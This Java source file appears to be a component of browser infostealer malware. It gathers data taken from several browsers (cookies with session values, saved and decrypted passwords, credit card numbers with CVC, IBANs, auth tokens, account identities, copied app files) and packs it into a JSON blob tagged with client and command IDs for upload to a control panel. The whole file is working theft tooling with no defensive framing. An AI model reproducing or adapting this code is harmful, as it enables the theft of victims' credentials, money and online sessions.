package dev.jbootstrap.payload.browser;

import java.util.List;
import java.util.Map;

import dev.jbootstrap.payload.api.Json;

/** Build JSON snapshot for panel upload (multi-browser). */
final class ChromeSetupJson {

    private ChromeSetupJson() {}

    static String build(
            String clientId,
            String commandId,
            String error,
            String exportDir,
            List<String> browserNames,
            Map<String, Map<String, Integer>> perBrowser,
            List<ChromeCdpClient.Cookie> cookies,
            List<ChromeSqliteReader.AutofillEntry> autofill,
            List<ChromeSqliteReader.PasswordEntry> passwords,
            List<ChromeSqliteReader.CardEntry> cards,
            List<ChromeSqliteReader.IbanEntry> ibans,
            List<ChromeSqliteReader.TokenEntry> tokens,
            List<ChromeAccountsReader.Account> accounts,
            List<String> copiedFiles,
            List<ClientAppInfo> apps) {

        int pwdDec = 0;
        int pwdV20 = 0;
        for (ChromeSqliteReader.PasswordEntry p : passwords) {
            if (p.encrypted()) {
                pwdV20++;
            } else if (p.password() != null && !p.password().isBlank()) {
                pwdDec++;
            }
        }

        StringBuilder sb = new StringBuilder(256 * 1024);
        sb.append('{');
        sb.append(Json.stringField("clientId", clientId)).append(',');
        sb.append(Json.stringField("commandId", commandId)).append(',');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.stringField("browser", String.join(", ", browserNames))).append(',');
        sb.append(Json.stringField("error", error == null ? "" : error)).append(',');
        sb.append(Json.stringField("exportDir", exportDir == null ? "" : exportDir)).append(',');

        sb.append("\"browsers\":[");
        for (int i = 0; i < browserNames.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            String name = browserNames.get(i);
            Map<String, Integer> st = perBrowser.getOrDefault(name, Map.of());
            sb.append('{');
            sb.append(Json.stringField("name", name)).append(',');
            sb.append(Json.intField("profiles", st.getOrDefault("profiles", 0))).append(',');
            sb.append(Json.intField("cookies", st.getOrDefault("cookies", 0))).append(',');
            sb.append(Json.intField("passwords", st.getOrDefault("passwords", 0))).append(',');
            sb.append(Json.intField("autofill", st.getOrDefault("autofill", 0)));
            sb.append('}');
        }
        sb.append("],");

        java.util.LinkedHashSet<String> profKeys = new java.util.LinkedHashSet<>();
        for (ChromeCdpClient.Cookie c : cookies) {
            if (c.browser() != null && !c.browser().isBlank()
                    && c.profile() != null && !c.profile().isBlank()) {
                profKeys.add(c.browser() + "/" + c.profile());
            }
        }
        for (ChromeSqliteReader.PasswordEntry p : passwords) {
            if (p.browser() != null && !p.browser().isBlank()
                    && p.profile() != null && !p.profile().isBlank()) {
                profKeys.add(p.browser() + "/" + p.profile());
            }
        }
        sb.append("\"profiles\":[");
        boolean firstProf = true;
        for (String key : profKeys) {
            if (!firstProf) {
                sb.append(',');
            }
            firstProf = false;
            sb.append('"').append(Json.escape(key)).append('"');
        }
        sb.append("],");

        sb.append("\"stats\":{");
        sb.append(Json.intField("browsers", browserNames.size())).append(',');
        sb.append(Json.intField("profiles", profKeys.size())).append(',');
        sb.append(Json.intField("cookies", cookies.size())).append(',');
        sb.append(Json.intField("autofill", autofill.size())).append(',');
        sb.append(Json.intField("passwords", passwords.size())).append(',');
        sb.append(Json.intField("passwordsDecrypted", pwdDec)).append(',');
        sb.append(Json.intField("passwordsV20", pwdV20)).append(',');
        sb.append(Json.intField("cards", cards.size())).append(',');
        sb.append(Json.intField("ibans", ibans.size())).append(',');
        sb.append(Json.intField("tokens", tokens.size())).append(',');
        sb.append(Json.intField("accounts", accounts.size()));
        sb.append("},");

        sb.append("\"copied\":[");
        for (int i = 0; i < copiedFiles.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            sb.append('"').append(Json.escape(copiedFiles.get(i))).append('"');
        }
        sb.append("],");

        sb.append("\"apps\":[");
        if (apps != null) {
            for (int i = 0; i < apps.size(); i++) {
                if (i > 0) {
                    sb.append(',');
                }
                ClientAppInfo a = apps.get(i);
                sb.append('{');
                sb.append(Json.stringField("id", nz(a.id()))).append(',');
                sb.append(Json.stringField("name", nz(a.name()))).append(',');
                sb.append(Json.boolField("found", a.found())).append(',');
                sb.append(Json.intField("files", a.files())).append(',');
                sb.append(Json.longField("bytes", a.bytes())).append(',');
                sb.append(Json.stringField("path", nz(a.path()))).append(',');
                sb.append(Json.stringField("error", nz(a.error())));
                sb.append('}');
            }
        }
        sb.append("],");

        appendCookies(sb, cookies);
        sb.append(',');
        appendAutofill(sb, autofill);
        sb.append(',');
        appendPasswords(sb, passwords);
        sb.append(',');
        appendCards(sb, cards);
        sb.append(',');
        appendIbans(sb, ibans);
        sb.append(',');
        appendTokens(sb, tokens);
        sb.append(',');
        appendAccounts(sb, accounts);
        sb.append('}');
        return sb.toString();
    }

    private static void appendCookies(StringBuilder sb, List<ChromeCdpClient.Cookie> cookies) {
        sb.append("\"cookies\":[");
        for (int i = 0; i < cookies.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeCdpClient.Cookie c = cookies.get(i);
            boolean hostOnly = CookieNetscape.isHostOnly(c.domain(), c.name());
            sb.append('{');
            sb.append(Json.stringField("browser", nz(c.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(c.profile()))).append(',');
            sb.append(Json.stringField("domain", c.domain())).append(',');
            sb.append(Json.stringField("name", c.name())).append(',');
            sb.append(Json.stringField("value", c.value())).append(',');
            sb.append(Json.stringField("path", c.path())).append(',');
            sb.append(Json.longField("expires", c.expires())).append(',');
            sb.append(Json.boolField("secure", c.secure())).append(',');
            sb.append(Json.boolField("httpOnly", c.httpOnly())).append(',');
            sb.append(Json.stringField("sameSite", nz(c.sameSite()))).append(',');
            sb.append(Json.boolField("hostOnly", hostOnly)).append(',');
            sb.append(Json.boolField("session", c.expires() <= 0));
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendAutofill(StringBuilder sb, List<ChromeSqliteReader.AutofillEntry> autofill) {
        sb.append("\"autofill\":[");
        for (int i = 0; i < autofill.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.AutofillEntry a = autofill.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(a.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(a.profile()))).append(',');
            sb.append(Json.stringField("name", a.name())).append(',');
            sb.append(Json.stringField("value", a.value())).append(',');
            sb.append(Json.intField("count", a.count()));
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendPasswords(StringBuilder sb, List<ChromeSqliteReader.PasswordEntry> passwords) {
        sb.append("\"passwords\":[");
        for (int i = 0; i < passwords.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.PasswordEntry p = passwords.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(p.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(p.profile()))).append(',');
            sb.append(Json.stringField("url", p.url())).append(',');
            sb.append(Json.stringField("username", p.username())).append(',');
            sb.append(Json.stringField("password", p.password())).append(',');
            sb.append(Json.boolField("encrypted", p.encrypted())).append(',');
            sb.append(Json.stringField("note", p.note()));
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendCards(StringBuilder sb, List<ChromeSqliteReader.CardEntry> cards) {
        sb.append("\"cards\":[");
        for (int i = 0; i < cards.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.CardEntry c = cards.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(c.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(c.profile()))).append(',');
            sb.append(Json.stringField("name", c.name())).append(',');
            sb.append(Json.intField("month", c.month())).append(',');
            sb.append(Json.intField("year", c.year())).append(',');
            sb.append(Json.stringField("number", c.number())).append(',');
            sb.append(Json.stringField("cvc", c.cvc()));
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendIbans(StringBuilder sb, List<ChromeSqliteReader.IbanEntry> ibans) {
        sb.append("\"ibans\":[");
        for (int i = 0; i < ibans.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.IbanEntry e = ibans.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(e.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(e.profile()))).append(',');
            sb.append(Json.stringField("nickname", e.nickname())).append(',');
            sb.append(Json.stringField("iban", e.iban()));
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendTokens(StringBuilder sb, List<ChromeSqliteReader.TokenEntry> tokens) {
        sb.append("\"tokens\":[");
        for (int i = 0; i < tokens.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.TokenEntry t = tokens.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(t.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(t.profile()))).append(',');
            sb.append(Json.stringField("service", t.service())).append(',');
            sb.append(Json.stringField("token", t.token())).append(',');
            sb.append(Json.stringField("binding_key", t.bindingKey()));
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendAccounts(StringBuilder sb, List<ChromeAccountsReader.Account> accounts) {
        sb.append("\"accounts\":[");
        for (int i = 0; i < accounts.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeAccountsReader.Account a = accounts.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(a.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(a.profile()))).append(',');
            sb.append(Json.stringField("email", a.email())).append(',');
            sb.append(Json.stringField("full_name", a.fullName())).append(',');
            sb.append(Json.stringField("given_name", a.givenName())).append(',');
            sb.append(Json.stringField("gaia", a.gaia()));
            sb.append('}');
        }
        sb.append(']');
    }

    private static String nz(String s) {
        return s == null ? "" : s;
    }
}
